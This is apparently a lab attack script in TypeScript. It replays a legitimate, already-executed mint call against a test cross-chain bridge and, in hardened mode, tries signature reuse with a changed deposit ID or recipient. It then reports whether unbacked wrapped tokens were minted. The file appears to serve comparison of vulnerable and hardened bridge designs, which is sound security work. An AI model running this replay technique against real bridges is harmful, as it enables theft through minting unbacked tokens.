// ATTACK 1 — Replay: copy a legitimate, already-executed mint call from Chain B's public history
// and submit it again to mint the same deposit multiple times.
// Prereq: relayer running + at least one deposit (npm run deposit).
import { Wallet, Contract, formatUnits } from "ethers";
import { ATTACKER_KEY } from "./config.js";
import { loadAbi, loadDeployments, providers, mintContractName, reason, saveResult } from "./lib.js";

async function main() {
  const addrs = loadDeployments();
  const { providerA, providerB } = providers();
  console.log(`=== Replay attack against the ${addrs.mode.toUpperCase()} bridge ===`);

  const attacker = new Wallet(ATTACKER_KEY, providerB);
  const mint = new Contract(addrs.mint, loadAbi(mintContractName(addrs.mode)), attacker);
  const wrapped = new Contract(addrs.wrapped, loadAbi("WrappedToken"), providerB);
  const token = new Contract(addrs.token, loadAbi("TestToken"), providerA);

  // Step 1: find a legitimate mint transaction on Chain B (all calldata is public)
  const events = await mint.queryFilter(mint.filters.Minted(), 0, "latest");
  if (events.length === 0) throw new Error("No mint found. Run the relayer + deposit.ts first.");
  const tx = await providerB.getTransaction((events[0] as any).transactionHash);
  const parsed = mint.interface.parseTransaction({ data: tx!.data })!;
  const unfreeze = (val: any): any =>
    Array.isArray(val) ? Array.from(val).map(unfreeze) : val;
  const args = unfreeze(parsed.args);
  console.log(`Copied legitimate ${parsed.name}(...) call from tx ${tx!.hash.slice(0, 12)}...`);

  const supplyBefore = await wrapped.totalSupply();
  const attempts: { label: string; accepted: boolean; reason?: string }[] = [];

  async function attempt(label: string, callArgs: any[]) {
    try {
      await (await mint.getFunction(parsed.name)(...callArgs)).wait();
      attempts.push({ label, accepted: true });
      console.log(`${label}: ACCEPTED`);
    } catch (e) {
      attempts.push({ label, accepted: false, reason: reason(e) });
      console.log(`${label}: REJECTED -> ${reason(e)}`);
    }
  }

  // Step 2: resubmit the identical call 3 times
  for (let i = 1; i <= 3; i++) await attempt(`Exact replay #${i}`, args);

  // Step 3 (hardened only): smarter replays that tweak the message but reuse the signatures
  if (addrs.mode === "hardened") {
    const [to, amount, depositId, sigs] = args;
    await attempt("Replay with fresh depositId (nonce bump)", [to, amount, depositId + 1000n, sigs]);
    await attempt("Replay redirected to attacker", [attacker.address, amount, depositId, sigs]);
  }

  const locked = await token.balanceOf(addrs.lock);
  const supply = await wrapped.totalSupply();
  const accepted = attempts.filter((a) => a.accepted).length;
  console.log(`\nReplays accepted:         ${accepted} of ${attempts.length}`);
  console.log(`Locked on Chain A:        ${formatUnits(locked, 18)} TOK`);
  console.log(`wTOK supply on Chain B:   ${formatUnits(supply, 18)} wTOK`);
  console.log(`Unbacked wTOK:            ${formatUnits(supply - locked, 18)}`);
  console.log(accepted ? ">>> ATTACK SUCCEEDED: bridge is insolvent." : ">>> ATTACK BLOCKED: supply still fully backed.");

  saveResult(`${addrs.mode}-replay`, {
    mode: addrs.mode, attack: "replay", attempts, accepted, total: attempts.length,
    lockedOnA: formatUnits(locked, 18), supplyBefore: formatUnits(supplyBefore, 18),
    supplyAfter: formatUnits(supply, 18), unbacked: formatUnits(supply - locked, 18),
  });
}

main().catch((err) => {
  console.error(err);
  process.exitCode = 1;
});
